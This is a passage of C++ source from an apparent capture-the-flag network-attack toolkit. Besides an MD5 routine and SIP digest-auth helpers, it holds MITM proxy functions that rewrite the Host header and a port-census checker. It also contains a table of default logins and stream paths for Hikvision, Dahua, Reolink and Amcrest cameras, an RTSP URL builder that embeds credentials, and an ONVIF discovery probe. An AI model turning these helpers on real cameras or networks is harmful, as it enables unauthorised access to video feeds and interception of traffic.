            0xf61e2562,0xc040b340,0x265e5a51,0xe9b6c7aa,0xd62f105d,0x02441453,0xd8a1e681,0xe7d3fbc8,
            0x21e1cde6,0xc33707d6,0xf4d50d87,0x455a14ed,0xa9e3e905,0xfcefa3f8,0x676f02d9,0x8d2a4c8a,
            0xfffa3942,0x8771f681,0x6d9d6122,0xfde5380c,0xa4beea44,0x4bdecfa9,0xf6bb4b60,0xbebfbc70,
            0x289b7ec6,0xeaa127fa,0xd4ef3085,0x04881d05,0xd9d4d039,0xe6db99e5,0x1fa27cf8,0xc4ac5665,
            0xf4292244,0x432aff97,0xab9423a7,0xfc93a039,0x655b59c3,0x8f0ccc92,0xffeff47d,0x85845dd1,
            0x6fa87e4f,0xfe2ce6e0,0xa3014314,0x4e0811a1,0xf7537e82,0xbd3af235,0x2ad7d2bb,0xeb86d391};
        static const int S[64] = {7,12,17,22,7,12,17,22,7,12,17,22,7,12,17,22,
            5,9,14,20,5,9,14,20,5,9,14,20,5,9,14,20,
            4,11,16,23,4,11,16,23,4,11,16,23,4,11,16,23,
            6,10,15,21,6,10,15,21,6,10,15,21,6,10,15,21};
        uint32_t m[16];
        for (int i = 0; i < 16; ++i)
            m[i] = p[i * 4] | (p[i * 4 + 1] << 8) | (p[i * 4 + 2] << 16) |
                   (static_cast<uint32_t>(p[i * 4 + 3]) << 24);
        uint32_t A = a, B = b, C = c, D = d;
        for (int i = 0; i < 64; ++i) {
            uint32_t F; int g;
            if (i < 16) { F = (B & C) | (~B & D); g = i; }
            else if (i < 32) { F = (D & B) | (~D & C); g = (5 * i + 1) % 16; }
            else if (i < 48) { F = B ^ C ^ D; g = (3 * i + 5) % 16; }
            else { F = C ^ (B | ~D); g = (7 * i) % 16; }
            F += A + K[i] + m[g];
            A = D; D = C; C = B; B += rol(F, S[i]);
        }
        a += A; b += B; c += C; d += D;
    }
    void update(const uint8_t *p, std::size_t n) {
        total += n;
        buf.insert(buf.end(), p, p + n);
        while (buf.size() >= 64) { block(buf.data()); buf.erase(buf.begin(), buf.begin() + 64); }
    }
    std::string finish() {
        uint64_t bits = total * 8;
        uint8_t pad = 0x80;
        update(&pad, 1);
        uint8_t z = 0;
        while (buf.size() != 56) update(&z, 1);
        uint8_t lb[8];
        for (int i = 0; i < 8; ++i) lb[i] = static_cast<uint8_t>(bits >> (8 * i));
        // Feed length directly (bypasses total accounting).
        buf.insert(buf.end(), lb, lb + 8);
        block(buf.data()); buf.clear();
        uint32_t words[4] = {a, b, c, d};
        std::string out;
        static const char *k = "0123456789abcdef";
        for (uint32_t w : words)
            for (int i = 0; i < 4; ++i) {
                uint8_t byte = static_cast<uint8_t>(w >> (8 * i));
                out += k[byte >> 4]; out += k[byte & 15];
            }
        return out;
    }
};
}  // namespace
std::string md5_hex(const std::string &input) {
    Md5 m;
    m.update(reinterpret_cast<const uint8_t *>(input.data()), input.size());
    return m.finish();
}
std::string sip_message(const char *method, const std::string &uri,
                        const std::string &from_tag, const std::string &call_id,
                        int cseq, const std::string &extra_headers) {
    std::string s = method;
    s += " " + uri + " SIP/2.0\r\n";
    s += "Via: SIP/2.0/UDP 192.168.1.50:5060;branch=z9hG4bK-ctf1\r\n";
    s += "From: <sip:ctf@192.168.1.50>;tag=" + from_tag + "\r\n";
    s += "To: <" + uri + ">\r\n";
    s += "Call-ID: " + call_id + "\r\n";
    s += "CSeq: " + std::to_string(cseq) + " " + method + "\r\n";
    s += extra_headers;
    s += "Content-Length: 0\r\n\r\n";
    return s;
}
bool parse_sip_response(const std::string &text, int &code_out, std::string &reason_out) {
    if (text.rfind("SIP/2.0 ", 0) != 0) return false;
    if (text.size() < 12) return false;
    code_out = std::stoi(text.substr(8, 3));
    std::size_t e = text.find('\r', 12);
    reason_out = text.substr(12, e == std::string::npos ? e : e - 12);
    return code_out >= 100 && code_out < 700;
}
std::string sip_digest_response(const std::string &user, const std::string &pass,
                                const std::string &realm, const std::string &nonce,
                                const char *method, const std::string &uri) {
    std::string ha1 = md5_hex(user + ":" + realm + ":" + pass);
    std::string ha2 = md5_hex(std::string(method) + ":" + uri);
    return md5_hex(ha1 + ":" + nonce + ":" + ha2);
}

// ---------- M459 MITM Proxy ----------
HttpRequest parse_http_request(const std::string &head) {
    HttpRequest r;
    std::size_t eol = head.find("\r\n");
    std::string line = head.substr(0, eol);
    std::size_t s1 = line.find(' '), s2 = line.rfind(' ');
    if (s1 == std::string::npos || s2 == s1) return r;
    r.method = line.substr(0, s1);
    r.path = line.substr(s1 + 1, s2 - s1 - 1);
    r.is_connect = (r.method == "CONNECT");
    std::string low = lower(head);
    std::size_t hp = low.find("\nhost:");
    if (hp != std::string::npos) {
        std::size_t e = head.find('\r', hp + 6);
        std::string h = head.substr(hp + 6, e == std::string::npos ? e : e - (hp + 6));
        std::size_t b = h.find_first_not_of(" \t");
        r.host = b == std::string::npos ? "" : h.substr(b);
    }
    r.ok = !r.method.empty() && !r.path.empty();
    return r;
}
std::string proxy_rewrite_host(const std::string &head, const std::string &new_host) {
    std::string low = lower(head);
    std::size_t hp = low.find("\nhost:");
    if (hp == std::string::npos) return head;
    std::size_t vs = head.find_first_not_of(" \t", hp + 6);
    std::size_t e = head.find('\r', vs);
    if (vs == std::string::npos || e == std::string::npos) return head;
    return head.substr(0, vs) + new_host + head.substr(e);
}

// ---------- M35 / M415 / M34 ----------
std::vector<std::string> census_findings(const HostRecord &h) {
    std::vector<std::string> out;
    for (uint16_t p : h.open_ports) {
        if (p == 23) out.push_back("M35: Telnet open - cleartext management");
        if (p == 21) out.push_back("M35: FTP open - cleartext credentials");
        if (p == 445) out.push_back("M35: SMB open - run M83 explorer");
        if (p == 554) out.push_back("M35: RTSP open - camera surface, run M34 audit");
        if (p == 1883) out.push_back("M35: MQTT open - check anonymous subscribe");
    }
    if (!h.banner.empty()) out.push_back("M35: banner: " + h.banner);
    if (out.empty()) out.push_back("M35: no notable findings on inventoried ports");
    return out;
}
std::vector<std::string> extract_links(const std::string &html,
                                       const std::string &base_host) {
    std::vector<std::string> out;
    std::string low = lower(html);
    std::size_t pos = 0;
    while ((pos = low.find("href=\"", pos)) != std::string::npos) {
        std::size_t b = pos + 6, e = html.find('"', b);
        if (e == std::string::npos) break;
        std::string link = html.substr(b, e - b);
        if (link.rfind("http://", 0) == 0 || link.rfind("https://", 0) == 0) {
            if (link.find(base_host) != std::string::npos) out.push_back(link);
        } else if (!link.empty() && link[0] == '/') {
            out.push_back("http://" + base_host + link);
        }
        pos = e + 1;
        if (out.size() >= 32) break;
    }
    return out;
}
const std::vector<DvrTarget> &dvr_audit_table() {
    static const std::vector<DvrTarget> k = {
        {"hikvision", "/Streaming/Channels/101", {"admin:12345", "admin:admin"}},
        {"dahua", "/cam/realmonitor?channel=1&subtype=0", {"admin:admin", "admin:888888"}},
        {"reolink", "/cgi-bin/api.cgi?cmd=Snap", {"admin:", "admin:admin"}},
        {"amcrest", "/cam/realmonitor?channel=1&subtype=0", {"admin:admin"}},
    };
    return k;
}
std::string rtsp_url(const std::string &host, const DvrTarget &t,
                     const std::string &user, const std::string &pass) {
    return "rtsp://" + user + ":" + pass + "@" + host + ":554" + t.rtsp_path;
}
std::string onvif_probe() {
    return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
           "<e:Envelope xmlns:e=\"http://www.w3.org/2003/05/soap-envelope\" "
           "xmlns:w=\"http://schemas.xmlsoap.org/ws/2004/08/addressing\" "
           "xmlns:d=\"http://schemas.xmlsoap.org/ws/2005/04/discovery\">"
           "<e:Header><w:MessageID>uuid:ctf-probe-1</w:MessageID>"
           "<w:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</w:To></e:Header>"
           "<e:Body><d:Probe><d:Types>dn:NetworkVideoTransmitter</d:Types>"
           "</d:Probe></e:Body></e:Envelope>";
}

}  // namespace redlan
